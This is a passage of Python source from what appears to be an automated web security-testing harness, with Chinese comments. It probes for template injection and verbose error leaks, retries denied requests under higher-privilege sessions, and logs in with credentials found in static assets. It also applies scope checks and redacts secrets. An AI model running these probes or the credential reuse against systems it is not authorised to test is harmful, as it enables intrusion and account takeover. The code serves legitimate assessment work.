                supported = bool(verdict.get("supported"))
                if not (passed and supported):
                    if verdict.get("tier") == evidence_assert.TIER_T2:
                        ref2, ln2, lp2 = audit_fn(
                            rundir, method="POST", url=endpoint,
                            request_body=a2, status=r2.status_code,
                            body=b2, source="ssti_diff", extra={"phase": "probe2"})
                        att2 = mk_att(task, "POST", endpoint, a2,
                                      r2.status_code, b2, False, reason, source="ssti_diff")
                        att2.update(_verdict_attempt_fields(verdict))
                        attach_att(att2, ev_ref=ref2, ev_refs=[ref2] if ref2 else [],
                                   log_path=lp2, audit_line=ln2)
                        _append_attempt(att2, attempts_out)
                        return _t2_finding_for(
                            task, verdict, attack="ssti", endpoint=endpoint, method="POST",
                            reason=reason, evidence_ref=ref2,
                            evidence_refs=[ref2] if ref2 else [], body=b2,
                            request_body=a2,
                            source="harness:param_differential:ssti")
                    continue
                ref0, ln0, lp0 = audit_fn(rundir, method="POST", url=endpoint, request_body=a0, status=r0.status_code, body=b0, source="ssti_diff", extra={"phase": "baseline"})
                ref1, ln1, lp1 = audit_fn(rundir, method="POST", url=endpoint, request_body=a1, status=r1.status_code, body=b1, source="ssti_diff", extra={"phase": "probe1"})
                ref2, ln2, lp2 = audit_fn(rundir, method="POST", url=endpoint, request_body=a2, status=r2.status_code, body=b2, source="ssti_diff", extra={"phase": "probe2"})
                ev_refs = [r for r in (ref0, ref1, ref2) if r]
                att0 = mk_att(task, "POST", endpoint, a0, r0.status_code, b0, False, "SSTI 基线对照（未求值）", source="ssti_diff")
                attach_att(att0, ev_ref=ref0, ev_refs=[ref0] if ref0 else None, log_path=lp0, audit_line=ln0)
                att1 = mk_att(task, "POST", endpoint, a1, r1.status_code, b1, False, f"{fld} 首次模板求值命中 391", source="ssti_diff")
                attach_att(att1, ev_ref=ref1, ev_refs=[ref1] if ref1 else None, log_path=lp1, audit_line=ln1)
                att2 = mk_att(task, "POST", endpoint, a2, r2.status_code, b2, True, f"{fld} 算术模板求值命中 391/551（{reason}）", source="ssti_diff")
                attach_att(att2, ev_ref=ref2, ev_refs=ev_refs, log_path=lp2, audit_line=ln2)
                ssti_post_res = _commit_confirmed_finding(
                    task, [att0, att1, att2], attempts_out, attack="ssti", endpoint=endpoint, method="POST",
                    title=f"服务端模板注入：{endpoint} 的 {fld} 参数求值可控",
                    model_evidence=json.dumps({"baseline": b0[:180], "probe1": b1[:180], "probe2": b2[:180]}, ensure_ascii=False),
                    request={"method": "POST", "url": endpoint, "json": req_payload},
                    response_short=b2, evidence_ref=ref2, evidence_refs=ev_refs,
                    source="harness:param_differential:ssti",
                    reason=f"{fld} 字面量未求值，双算术模板求值命中 391/551（{reason}）",
                    verdict=verdict,
                )
                if ssti_post_res is not None:
                    if not _should_continue_ctf_extract(ssti_post_res):
                        return ssti_post_res
                    best_t3_finding = ssti_post_res
                    confirmed_param = fld
                    break

    # 3d. verbose_error 畸形参数/路径 ID 类型错误采集
    if attack == "verbose_error":
        probe_val = "'\"{{[]"
        base_obs = None
        base_ref = ""
        if method == "GET":
            try:
                b_resp = req_fn("GET", endpoint, timeout=10, allow_redirects=False)
                b_actor = (
                    getattr(b_resp, "identity_used", None)
                    or (runtime.get("task_auth") or {}).get("identity_id")
                    or "anonymous"
                )
                base_ref, _bln, _blp = audit_fn(
                    rundir, method="GET", url=endpoint, status=b_resp.status_code,
                    body=(b_resp.text or "")[:600], identity=b_actor, source="verbose_error:baseline",
                )
                base_obs = {"status": b_resp.status_code, "body": b_resp.text or ""}
            except Exception:                                     # noqa: BLE001
                base_obs = None
            segs = [s for s in (parts.path or "").split("/") if s]
            typed_id_pos = [
                idx for idx in contracts.id_positions(parts.path)
                if 0 <= idx < len(segs)
                and re.fullmatch(r"\d+|[0-9a-f]{8}(?:-[0-9a-f]{4}){3}-[0-9a-f]{12}", segs[idx], re.I)
            ]
            used_path_mut = False
            actual_q_keys = {
                k for k, _v in urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
            }
            declared_q = set(contracts.sanitize_param_names(rc.get("query_params") or ()))
            query_err_cands = [p for p in q_cands if p in actual_q_keys or p in declared_q]
            if query_err_cands:
                p = query_err_cands[0]
                q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                q[p] = probe_val
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), ""))
            elif typed_id_pos:
                mut_segs = list(segs)
                mut_segs[typed_id_pos[-1]] = "parallax_invalid_id"
                mut_path = ("/" if (parts.path or "").startswith("/") else "") + "/".join(mut_segs)
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, mut_path, parts.query, ""))
                used_path_mut = True
            else:
                q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                q["__parallax_err"] = probe_val
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), ""))
            req_args = {"method": "GET", "url": u}
            try:
                resp = req_fn("GET", u, timeout=10, allow_redirects=False)
            except Exception:                                     # noqa: BLE001
                return None
            if used_path_mut and resp.status_code == 404 and isinstance(base_obs, dict) and base_obs.get("status") != 404:
                q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
                q["__parallax_err"] = probe_val
                u = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), ""))
                req_args = {"method": "GET", "url": u}
                try:
                    resp = req_fn("GET", u, timeout=10, allow_redirects=False)
                except Exception:                                 # noqa: BLE001
                    return None
        else:
            p = (b_cands or ["input"])[0]
            u = endpoint
            structured_v, _ptr_v = _structured_write_payload(rc, p, probe_val)
            ct_v = str(rc.get("content_type") or "").lower()
            is_mp_v = ("multipart" in ct_v) or (
                not ct_v and (rc.get("has_file_input") is True or rc.get("file_fields"))
            )
            if structured_v is not None:
                payload_v = structured_v
                kw_v, audit_v, _enc_v = _first_write_send_kwargs(task, payload_v, prefer_json=True)
                req_args = {"method": method, "url": u, "json": payload_v}
            elif is_mp_v:
                payload_v = _write_payload_with_siblings(task, p, probe_val)
                kw_v, audit_v, _enc_v = _first_write_send_kwargs(task, payload_v, prefer_json=False)
                req_args = {"method": method, "url": u, "data": audit_v}
            else:
                payload_v = {p: probe_val}
                kw_v = {"json": payload_v}
                audit_v = json.dumps(payload_v, ensure_ascii=False)
                req_args = {"method": method, "url": u, "json": payload_v}
            try:
                resp = req_fn(method, u, timeout=10, allow_redirects=False, **kw_v)
            except Exception:                                     # noqa: BLE001
                return None
        actor_id = (
            getattr(resp, "identity_used", None)
            or (runtime.get("task_auth") or {}).get("identity_id")
            or "anonymous"
        )
        ref, ln, lp = audit_fn(rundir, method=method, url=u, status=resp.status_code, body=(resp.text or "")[:600],
                               identity=actor_id, source="verbose_error")
        ev_refs = [r for r in (base_ref, ref) if r]
        ctx = _build_ctx(
            task, actor_id=actor_id, req_method=method, req_url=u,
            req_body=json.dumps(req_args), resp=resp, baseline=base_obs, runtime=runtime,
        )
        verdict = evidence_assert.assess_evidence(
            "verbose_error", resp.text or "", json.dumps(req_args), resp.status_code, "", context=ctx,
        )
        verdict = _pin_task_resource(verdict, endpoint)
        passed = bool(verdict.get("passed"))
        reason = str(verdict.get("reason") or "")
        supported = bool(verdict.get("supported"))
        att = mk_att(task, method, u, json.dumps(req_args), resp.status_code, resp.text or "",
                     bool(passed and supported), reason, source="verbose_error")
        att.update(_verdict_attempt_fields(verdict))
        attach_att(att, ev_ref=ref, ev_refs=ev_refs or None, log_path=lp, audit_line=ln)
        if not (passed and supported):
            _append_attempt(att, attempts_out)
            return _t2_finding_for(
                task, verdict, attack="verbose_error", endpoint=endpoint, method=method,
                reason=reason, evidence_ref=ref, evidence_refs=ev_refs,
                body=resp.text or "", request_body=json.dumps(req_args),
                source="harness:param_differential:verbose_error")
        return _commit_confirmed_finding(
            task, [att], attempts_out, attack="verbose_error", endpoint=endpoint, target=u, method=method,
            title=f"详细报错信息泄露：{u}", model_evidence=(resp.text or ""),
            request=req_args, response_short=(resp.text or ""),
            evidence_ref=ref, evidence_refs=ev_refs,
            source="harness:param_differential:verbose_error", reason=reason, verdict=verdict,
        )

    import deep_verify
    if attack in deep_verify.SUPPORTED_ATTACKS and deep_verify.deep_verify_enabled():
        dv_task = task
        if (best_t3_finding is not None or skip_safe_by_caller) and isinstance(task, dict):
            dv_task = dict(task, _skip_safe_proof=True)
            if confirmed_param:
                dv_task["_confirmed_param"] = confirmed_param
            if confirmed_sep:
                dv_task["_confirmed_sep"] = confirmed_sep
        dv_res = deep_verify.run_deep_verify(dv_task, attempts, runtime, attempts_out=attempts_out)
        if dv_res is not None:
            if best_t3_finding is None or dv_res.get("ctf_flag_matched") is True or dv_res.get("ctf_flag_value"):
                return dv_res

    return best_t3_finding


def run_param_differential(task, attempts, runtime, *, attempts_out=None):
    first_atts: list[dict] = []
    auth_denied: list[int] = []
    res = _run_param_differential_once(
        task, attempts, runtime, attempts_out=first_atts, auth_denied_out=auth_denied,
    )
    if res is not None:
        if attempts_out is not None:
            attempts_out.extend(first_atts)
        return res

    t = task if isinstance(task, dict) else {}
    attack = str(t.get("attack") or "").strip().lower()
    endpoint = str(t.get("endpoint") or "").strip()
    task_auth = runtime.get("task_auth") if isinstance(runtime, dict) and isinstance(runtime.get("task_auth"), dict) else None
    raw_fixed = t.get("identity_id")
    has_fixed = (isinstance(raw_fixed, str) and bool(raw_fixed.strip())) or bool(t.get("pin_session"))

    def _only_auth_denied(att_list) -> bool:
        saw_deny = False
        for a in att_list or ():
            if not isinstance(a, dict):
                continue
            st = a.get("status")
            if isinstance(st, int) and not isinstance(st, bool):
                if 200 <= st < 300:
                    return False
                if st in (401, 403):
                    saw_deny = True
        return saw_deny

    should_escalate_session = (
        attack in _TECH_SESSION_ESCALATION_ATTACKS
        and bool(endpoint)
        and not (has_fixed or t.get("anonymous"))
        and isinstance(task_auth, dict)
        and not (task_auth.get("pin_session") or task_auth.get("auth_conflict"))
        and (bool(auth_denied) or _only_auth_denied(first_atts) or _only_auth_denied(attempts))
    )

    if should_escalate_session:
        alt_id, merged_sessions = _select_higher_priv_tech_session(t, endpoint, runtime)
        if alt_id:
            orig_id = task_auth.get("identity_id")
            orig_sessions = task_auth.get("sessions")
            retry_atts: list[dict] = []
            try:
                task_auth["identity_id"] = alt_id
                task_auth["sessions"] = merged_sessions
                tools.set_identity(alt_id, sessions=merged_sessions)
                retry_res = _run_param_differential_once(
                    t, attempts, runtime, attempts_out=retry_atts,
                )
            finally:
                task_auth["identity_id"] = orig_id
                task_auth["sessions"] = orig_sessions
                tools.set_identity(
                    orig_id or "anonymous",
                    sessions=(orig_sessions if isinstance(orig_sessions, dict) else {"anonymous": {}}),
                )
            if attempts_out is not None:
                attempts_out.extend(first_atts)
                attempts_out.extend(retry_atts)
            return retry_res

    if attempts_out is not None:
        attempts_out.extend(first_atts)
    return None


def _load_l0_auth_session_cookie_names(rundir, endpoint):
    """仅从同源 l0_auth.json 提取会话 Cookie 名称列表（仅用于“是否会话 Cookie”判定，不作属性证据）。"""
    if not rundir:
        return []
    fpath = os.path.join(rundir, "l0_auth.json")
    if not os.path.isfile(fpath):
        return []
    try:
        with open(fpath, encoding="utf-8") as fh:
            obj = json.load(fh)
    except (OSError, ValueError):
        return []
    if not isinstance(obj, dict):
        return []
    import slot_asserts as _sa
    ep_origin = contracts.url_origin(endpoint)
    names = []
    for ident in obj.get("identities") or ():
        if not isinstance(ident, dict):
            continue
        sess = ident.get("session") if isinstance(ident.get("session"), dict) else {}
        id_origin = str(ident.get("origin") or sess.get("origin") or obj.get("origin") or "").strip()
        if id_origin and ep_origin and contracts.url_origin(id_origin) != ep_origin:
            continue
        for c in sess.get("cookies") or ():
            cname = ""
            if isinstance(c, dict) and c.get("name"):
                cname = str(c["name"]).strip()
            elif isinstance(c, str) and "=" in c:
                cname = c.split("=", 1)[0].strip()
            if cname and cname.lower() not in _sa._NON_SESSION_COOKIES and cname not in names:
                names.append(cname)
    return names


def _resolve_l0_http_pointer(rundir, pointer):
    """把 `l0_http/<file>.jsonl#L<n>` 解析为真实原始记录（严格限制在 <rundir>/l0_http/ 目录内）。"""
    if not rundir or not isinstance(pointer, str):
        return None
    m = re.fullmatch(r"(l0_http/[^#\s]+\.jsonl)#L([1-9][0-9]*)", pointer.strip())
    if not m:
        return None
    rel_path, lineno = m.group(1), int(m.group(2))
    http_dir = os.path.realpath(os.path.join(rundir, "l0_http"))
    cand = os.path.realpath(os.path.join(rundir, rel_path))
    try:
        if os.path.commonpath([cand, http_dir]) != http_dir or cand == http_dir:
            return None
    except ValueError:
        return None
    if not os.path.isfile(cand):
        return None
    try:
        with open(cand, encoding="utf-8") as fh:
            for idx, line in enumerate(fh, 1):
                if idx == lineno:
                    obj = json.loads(line)
                    return obj if isinstance(obj, dict) else None
    except (OSError, ValueError):
        return None
    return None


def _load_l0_http_cookie_records(rundir, endpoint):
    """仅从 `<rundir>/l0_http/` 读取原始 Set-Cookie 签发记录，校验同源与域作用域。"""
    import slot_asserts as _sa
    if not rundir:
        return []
    ep_origin = contracts.url_origin(endpoint)
    try:
        ep_host = (urllib.parse.urlsplit(endpoint).hostname or "").lower()
    except ValueError:
        ep_host = ""

    raw_records = []
    seen_pointers = set()

    # 1) 优先消费 l0_headers.json 里登记的 l0_http 指针
    hdr_path = os.path.join(rundir, "l0_headers.json")
    if os.path.isfile(hdr_path):
        try:
            with open(hdr_path, encoding="utf-8") as fh:
                hdr_obj = json.load(fh)
        except (OSError, ValueError):
            hdr_obj = None
        if isinstance(hdr_obj, dict):
            for entry in hdr_obj.get("set_cookie_pointers") or ():
                ptr = entry.get("pointer") if isinstance(entry, dict) else (entry if isinstance(entry, str) else None)
                if not ptr or ptr in seen_pointers:
                    continue
                rec = _resolve_l0_http_pointer(rundir, ptr)
                if rec is not None:
                    seen_pointers.add(ptr)
                    raw_records.append((ptr, rec))

    # 2) 若尚未读到记录，扫描 <rundir>/l0_http/set_cookie.jsonl
    default_jsonl = os.path.join(rundir, "l0_http", "set_cookie.jsonl")
    if not raw_records and os.path.isfile(default_jsonl):
        try:
            with open(default_jsonl, encoding="utf-8") as fh:
                for idx, line in enumerate(fh, 1):
                    line = line.strip()
                    if not line:
                        continue
                    try:
                        rec = json.loads(line)
                    except ValueError:
                        continue
                    if not isinstance(rec, dict):
                        continue
                    ptr = str(rec.get("pointer") or f"l0_http/set_cookie.jsonl#L{idx}")
                    if ptr not in seen_pointers:
                        seen_pointers.add(ptr)
                        raw_records.append((ptr, rec))
        except OSError:
            pass

    parsed = []
    seen_cookie_keys = set()
    for ptr, rec in raw_records:
        rec_url = str(rec.get("url") or "").strip()
        if not rec_url:
            continue
        rec_origin = contracts.url_origin(rec_url)
        if ep_origin and rec_origin != ep_origin:
            continue
        sc_list = rec.get("set_cookie")
        if isinstance(sc_list, str):
            sc_list = [sc_list]
        if not isinstance(sc_list, list):
            continue
        for raw_sc in sc_list:
            if not isinstance(raw_sc, str) or not raw_sc.strip():
                continue
            for part in _sa._split_set_cookie_header(raw_sc):
                pc = _sa._parse_set_cookie(part)
                if pc is None:
                    continue
                if pc.get("domain") and ep_host and not _sa._domain_matches(pc["domain"], ep_host):
                    continue
                dedup_k = (
                    pc.get("name"),
                    pc.get("domain") or "",
                    pc.get("path") or "/",
                    bool(pc.get("httponly")),
                    bool(pc.get("secure")),
                    pc.get("samesite"),
                )
                if dedup_k in seen_cookie_keys:
                    continue
                seen_cookie_keys.add(dedup_k)
                pc["source_ref"] = ptr
                pc["issuer_url"] = rec_url
                pc["issuer_method"] = str(rec.get("method") or "GET").upper()
                pc["issuer_identity"] = str(rec.get("identity") or "anonymous")
                pc["issuer_status"] = rec.get("status")
                parsed.append(pc)
    return parsed


_CRED_LOGIN_PATH_RE = re.compile(
    r"(?:^|/)(?:auth/login|auth/token|auth/session|[a-z0-9_]*[-_](?:login|signin|session|token)|login|signin|sign-in|session|sessions|token|oauth/token|authenticate)(?:/|$)",
    re.I,
)
_CRED_NON_LOGIN_PATH_RE = re.compile(
    r"(?:^|/)(?:logout|signout|sign-out|register|signup|sign-up|reset|forgot)(?:/|$)",
    re.I,
)
_CRED_QUOTED_URL_RE = re.compile(r"""["']((?:https?://[^"'\s]{4,180}|/[A-Za-z0-9_./\-]{2,140}))["']""")
_CRED_TOKEN_RESP_KEYS = (
    "token", "access_token", "jwt", "id_token", "session",
    "session_id", "session_token", "sid", "api_token", "auth_token", "bearer",
)


def _normalize_same_origin_auth_url(raw_url, ep_origin: str) -> str:
    """将候选认证路径/URL 归一化为严格同源 URL；跨源、协议相对、静态后缀或歧义语法一律丢弃。"""
    if not ep_origin or not isinstance(raw_url, str):
        return ""
    s = raw_url.strip()
    if not s or s.startswith("//"):
        return ""
    if s.startswith("/"):
        cand = ep_origin.rstrip("/") + s
    elif s.lower().startswith(("http://", "https://")):
        cand = s
    else:
        return ""
    cand = cand.split("#", 1)[0].strip()
    if not cand or contracts.url_origin(cand) != ep_origin:
        return ""
    if contracts.has_ambiguous_url_syntax(cand) or contracts.has_placeholders(cand):
        return ""
    path = contracts.url_path(cand)
    if not path or contracts.STATIC_EXT_RE.search(path) or _CRED_NON_LOGIN_PATH_RE.search(path):
        return ""
    if tools.SCOPE_HOSTS:
        try:
            tools.check_scope(cand)
        except Exception:                                         # noqa: BLE001
            return ""
    return cand


def _discover_same_origin_login_urls(body_text: str, endpoint: str, rundir, runtime) -> list[str]:
    """按优先级定位同源登录端点：1) 资源文本显式同源认证路径 -> 2) l0_auth.json -> 3) l0_endpoints.json POST 认证入口。"""
    ep_origin = contracts.url_origin(endpoint)
    if not ep_origin:
        return []
    found: list[str] = []

    def _add_cand(u, *, require_login_path: bool = False) -> None:
        norm = _normalize_same_origin_auth_url(u, ep_origin)
        if not norm:
            return
        if require_login_path and not _CRED_LOGIN_PATH_RE.search(contracts.url_path(norm)):
            return
        if norm not in found:
            found.append(norm)

    # 1) 静态资源内显式出现的同源认证路径
    for m in _CRED_QUOTED_URL_RE.finditer(str(body_text or "")):
        _add_cand(m.group(1), require_login_path=True)

    # 2) l0_auth.json / runtime['auth_context'] 已登记的同源 login.url
    auth_objs = []
    if isinstance(runtime, dict) and isinstance(runtime.get("auth_context"), dict):
        auth_objs.append(runtime["auth_context"])
    if rundir:
        try:
            disk_auth = auth.load(rundir)
            if isinstance(disk_auth, dict):
                auth_objs.append(disk_auth)
        except Exception:                                         # noqa: BLE001
            pass
    for a_obj in auth_objs:
        top_login = a_obj.get("login")
        if isinstance(top_login, dict):
            _add_cand(top_login.get("url"), require_login_path=False)
        for ident in a_obj.get("identities") or ():
            if not isinstance(ident, dict):
                continue
            id_login = ident.get("login")
            if isinstance(id_login, dict):
                _add_cand(id_login.get("url"), require_login_path=False)

    # 3) l0_endpoints.json 中路径匹配认证入口的同源 POST 端点
    if rundir:
        try:
            l0_eps = state.read(rundir, "l0")
        except Exception:                                         # noqa: BLE001
            l0_eps = None
        if isinstance(l0_eps, list):
            for ep in l0_eps:
                if not isinstance(ep, dict):
                    continue
                rc = ep.get("request_contract") if isinstance(ep.get("request_contract"), dict) else {}
                ep_m = str(ep.get("method") or rc.get("method") or "GET").upper()
                if ep_m == "POST":
                    _add_cand(ep.get("url"), require_login_path=True)

    return found[:2]


def _check_cred_login_response(resp) -> tuple[bool, str, list[dict], str]:
    """严判登录响应是否真实签发会话/令牌（拒绝失败提示文案与无凭据空 200）。"""
    import slot_asserts as _sa
    if resp is None:
        return False, "", [], "no_response"
    st = getattr(resp, "status_code", None)
    if not isinstance(st, int) or isinstance(st, bool):
        return False, "", [], "invalid_status"
    raw_text = getattr(resp, "text", None)
    body_text = raw_text if isinstance(raw_text, str) else ""
    if evidence_assert._LOGIN_FAILURE_BODY_RE.search(body_text):
        return False, "", [], "login_failure_body"

    hdrs_low = _lower_headers(getattr(resp, "headers", None))
    loc = hdrs_low.get("location", "")
    if st in (301, 302, 303, 307, 308) and loc and _AUTH_REDIRECT_PATH_RE.search(loc):
        return False, "", [], "redirect_to_login"

    session_cookies: list[dict] = []
    for raw_sc in _extract_set_cookies(resp):
        parts = _sa._split_set_cookie_header(raw_sc) if isinstance(raw_sc, str) else [raw_sc]
        for part in parts:
            if not isinstance(part, str) or "=" not in part:
                continue
            nv = part.split(";", 1)[0]
            if "=" not in nv:
                continue
            cname_raw, cval_raw = nv.split("=", 1)
            cname = cname_raw.strip()
            cval = cval_raw.strip()
            if (
                cname
                and cname.lower() not in _sa._NON_SESSION_COOKIES
                and cval
                and cval.lower() not in ("deleted", "null", "none", '""')
            ):
                session_cookies.append({"name": cname, "value": cval})

    issued_token = ""
    if 200 <= st < 300:
        parsed = evidence_assert._try_parse_json(body_text)
        if isinstance(parsed, dict):
            if (
                parsed.get("ok") is False
                or parsed.get("success") is False
                or parsed.get("authenticated") is False
                or (isinstance(parsed.get("error"), str) and parsed["error"].strip())
            ):
                return False, "", [], "json_error_flag"
            containers = [parsed] + [
                parsed[wk]
                for wk in ("data", "result", "auth", "session")
                if isinstance(parsed.get(wk), dict)
            ]
            for box in containers:
                for tk in _CRED_TOKEN_RESP_KEYS:
                    tv = box.get(tk)
                    if (
                        isinstance(tv, str)
                        and len(tv.strip()) >= 6
                        and not evidence_assert._REDACTED_CRED_RE.match(tv.strip())
                    ):
                        issued_token = tv.strip()
                        break
                if issued_token:
                    break

    if 200 <= st < 300 and (issued_token or session_cookies):
        return True, issued_token, session_cookies, "ok"
    if st in (302, 303) and session_cookies:
        return True, "", session_cookies, "ok_cookie_redirect"
    if 200 <= st < 300:
        return False, "", [], "no_token_or_session_cookie"
    return False, "", [], f"http_{st}"


def _extract_json_token_values(body_text: str) -> list[str]:
    """提取登录响应 JSON 中所有令牌/密钥字段值，供审计落盘前全量脱敏。"""
    parsed = evidence_assert._try_parse_json(body_text)
    if not isinstance(parsed, dict):
        return []
    containers = [parsed] + [
        parsed[wk]
        for wk in ("data", "result", "auth", "session")
        if isinstance(parsed.get(wk), dict)
    ]
    vals: list[str] = []
    for box in containers:
        for tk in (*_CRED_TOKEN_RESP_KEYS, "refresh_token", "secret", "api_key"):
            tv = box.get(tk)
            if isinstance(tv, str) and len(tv.strip()) >= 6 and tv.strip() not in vals:
                vals.append(tv.strip())
    return vals


def _scrub_cred_secrets(text: str, secrets_to_mask) -> str:
    """将候选密钥及新签发令牌统一替换为指纹/脱敏标记，确保落盘零明文泄漏。"""
    out = str(text or "")
    for item in secrets_to_mask or ():
        if isinstance(item, tuple) and len(item) == 2:
            raw_s, repl = item
        else:
            raw_s, repl = item, "<redacted>"
        if isinstance(raw_s, str) and raw_s and raw_s in out:
            out = out.replace(raw_s, repl)
    return auth.redact(out)


def _verify_credential_in_asset_online(task, endpoint: str, body_text: str, rundir, runtime):
    """对静态资源中的候选凭据执行严格同源、完全隔离（isolated_request_fn）的在线登录验真与负向对照。
    所有落盘字段（login_proof / 审计日志）仅保存 12 位 sha256 指纹，绝不落明文密钥。
    """
    if os.environ.get("FX_CRED_ASSET_VERIFY", "1").strip() == "0":
        return None, []
    iso_fn = runtime.get("isolated_request_fn") if isinstance(runtime, dict) else None
    audit_fn = runtime.get("audit_fn") if isinstance(runtime, dict) else None
    if not callable(iso_fn):
        return None, []
    cands = evidence_assert.credential_candidates(body_text)
    acct = evidence_assert.credential_account(body_text)
    if not cands or not isinstance(acct, str) or not acct.strip():
        return None, []
    ep_origin = contracts.url_origin(endpoint)
    if not ep_origin:
        return None, []
    login_urls = _discover_same_origin_login_urls(body_text, endpoint, rundir, runtime)
    if not login_urls:
        return None, []

    m_ak = re.search(r'"(account|username|user|login|sub)"\s*:\s*"', str(body_text or ""), re.I)
    m_sk = re.search(
        r"""(?:["'](key|secret|token|password|passwd|api[_-]?key|access[_-]?key)["']\s*:|\b(key|secret|token|password|passwd)\s*=)""",
        str(body_text or ""),
        re.I,
    )
    ak0 = m_ak.group(1) if m_ak else "account"
    sk0 = (m_sk.group(1) or m_sk.group(2)) if m_sk else "password"
    key_pairs = list(dict.fromkeys([(ak0, sk0), ("account", "key"), ("username", "password")]))[:3]
    all_cand_masks = [
        (cv, f"<redacted:sha256:{hashlib.sha256(cv.encode('utf-8')).hexdigest()[:12]}>")
        for _, cv in cands
        if isinstance(cv, str) and cv
    ]

    tried_fps: list[str] = []
    last_url = login_urls[0]
    last_status = None
    last_reason = "login_rejected"
    last_refs: list[str] = []

    for login_url in login_urls:
        fake_endpoint = False
        for _ckind, cand_val in cands[:2]:
            if fake_endpoint or not isinstance(cand_val, str) or not cand_val:
                continue
            fp12 = hashlib.sha256(cand_val.encode("utf-8")).hexdigest()[:12]
            fp_tag = f"<redacted:sha256:{fp12}>"
            for uk, pk in key_pairs:
                if tools.SCOPE_HOSTS:
                    try:
                        tools.check_scope(login_url)
                    except Exception:                             # noqa: BLE001
                        last_reason = "out_of_scope"
                        continue
                try:
                    pos_resp = iso_fn(
                        "POST",
                        login_url,
                        json={uk: acct, pk: cand_val},
                        timeout=8,
                        allow_redirects=False,
                    )
                except Exception as exc:                          # noqa: BLE001
                    last_url = login_url
                    last_reason = f"transport_error:{type(exc).__name__}"
                    continue

                pos_st = getattr(pos_resp, "status_code", None)
                if isinstance(pos_st, int) and not isinstance(pos_st, bool) and fp12 not in tried_fps:
                    tried_fps.append(fp12)
                pos_raw = getattr(pos_resp, "text", None)
                pos_body = pos_raw if isinstance(pos_raw, str) else ""
                pos_ok, issued_tok, pos_cookies, pos_why = _check_cred_login_response(pos_resp)
                pos_resp_tokens = _extract_json_token_values(pos_body)
                pos_ref = ""
                if callable(audit_fn):
                    safe_req = json.dumps(
                        {"account": acct, "fields": [uk, pk], "secret_sha256_12": fp12},
                        ensure_ascii=False,
                    )
                    safe_pos_body = _scrub_cred_secrets(
                        pos_body,
                        [(cand_val, fp_tag), *all_cand_masks, (issued_tok, "<redacted>")]
                        + [(tok_v, "<redacted>") for tok_v in pos_resp_tokens]
                        + [(c["value"], "<redacted>") for c in pos_cookies],
                    )
                    try:
                        p_ref, _, _ = audit_fn(
                            rundir,
                            method="POST",
                            url=login_url,
                            request_body=safe_req,
                            status=pos_st,
                            body=safe_pos_body[:600],
                            identity="anonymous",
                            source="passive:credential_in_asset:verify",
                            extra={"phase": "cred_login_probe", "secret_sha256_12": fp12},
                        )
                        if isinstance(p_ref, str) and p_ref.strip():
                            pos_ref = p_ref.strip()
                    except Exception:                             # noqa: BLE001
                        pos_ref = ""

                if not pos_ok:
                    last_url = login_url
                    last_status = pos_st
                    last_reason = pos_why
                    if pos_ref:
                        last_refs = [pos_ref]
                    continue

                # 强制负向对照：同账号 + 错误密钥必须被服务端拒绝，防止假 200 端点误判 T3
                ctrl_val = f"{cand_val}_invalid_ctrl"
                try:
                    neg_resp = iso_fn(
                        "POST",
                        login_url,
                        json={uk: acct, pk: ctrl_val},
                        timeout=8,
                        allow_redirects=False,
                    )
                except Exception as exc:                          # noqa: BLE001
                    last_url = login_url
                    last_status = pos_st
                    last_reason = f"negative_control_error:{type(exc).__name__}"
                    if pos_ref:
                        last_refs = [pos_ref]
                    continue

                neg_st = getattr(neg_resp, "status_code", None)
                neg_raw = getattr(neg_resp, "text", None)
                neg_body = neg_raw if isinstance(neg_raw, str) else ""
                neg_ok, neg_tok, neg_cookies, _ = _check_cred_login_response(neg_resp)
                neg_resp_tokens = _extract_json_token_values(neg_body)
                neg_ref = ""
                if callable(audit_fn):
                    safe_neg_req = json.dumps(
                        {"account": acct, "fields": [uk, pk], "control": "invalid_secret"},
                        ensure_ascii=False,
                    )
                    safe_neg_body = _scrub_cred_secrets(
                        neg_body,
                        [(ctrl_val, "<redacted_invalid_ctrl>"), (cand_val, fp_tag), *all_cand_masks,
                         (issued_tok, "<redacted>"), (neg_tok, "<redacted>")]
                        + [(tok_v, "<redacted>") for tok_v in (*pos_resp_tokens, *neg_resp_tokens)]
                        + [(c["value"], "<redacted>") for c in neg_cookies],
                    )
                    try:
                        n_ref, _, _ = audit_fn(
                            rundir,
                            method="POST",
                            url=login_url,
                            request_body=safe_neg_req,
                            status=neg_st,
                            body=safe_neg_body[:600],
                            identity="anonymous",
                            source="passive:credential_in_asset:verify",
                            extra={"phase": "cred_negative_control"},
                        )
                        if isinstance(n_ref, str) and n_ref.strip():
                            neg_ref = n_ref.strip()
                    except Exception:                             # noqa: BLE001
                        neg_ref = ""

                if neg_ok:
                    last_url = login_url
                    last_status = neg_st
                    last_reason = "negative_control_accepted"
                    last_refs = [r for r in (pos_ref, neg_ref) if r]
                    fake_endpoint = True
                    break

                if rundir and (issued_tok or pos_cookies):
                    try:
                        ident_entry: dict = {
                            "identity_id": f"derived-asset-{acct}-{fp12[:6]}",
                            "origin": ep_origin,
                            "claims": {"sub": acct},
                        }
                        if issued_tok:
                            ident_entry["bearer"] = issued_tok
                        if pos_cookies:
                            ident_entry["cookies"] = [dict(c, domain="", path="/") for c in pos_cookies]
                        auth.register_derived_identity(
                            rundir,
                            {"identities": [ident_entry]},
                            target_origin=ep_origin,
                            reopen_blocked=True,
                        )
                    except Exception:                             # noqa: BLE001
                        pass

                return (
                    {
                        "attempted": True,
                        "ok": True,
                        "values": list(tried_fps),
                        "success_value": fp12,
                        "login_url": login_url,
                        "status": pos_st,
                        "reason": "verified_with_negative_control",
                    },
                    [r for r in (pos_ref, neg_ref) if r],
                )

    if not tried_fps:
        return None, []
    return (
        {
            "attempted": True,
            "ok": False,
            "values": list(tried_fps),
            "success_value": None,
            "login_url": last_url,
            "status": last_status,
            "reason": last_reason,
        },
        last_refs,
    )


# 原语 4：响应头 / Cookie 属性 / CORS / 敏感文件 / 目录与配置被动审计
def run_passive_http_audit(task, attempts, runtime, *, attempts_out=None):
    attack = str(task.get("attack") or "").strip().lower()
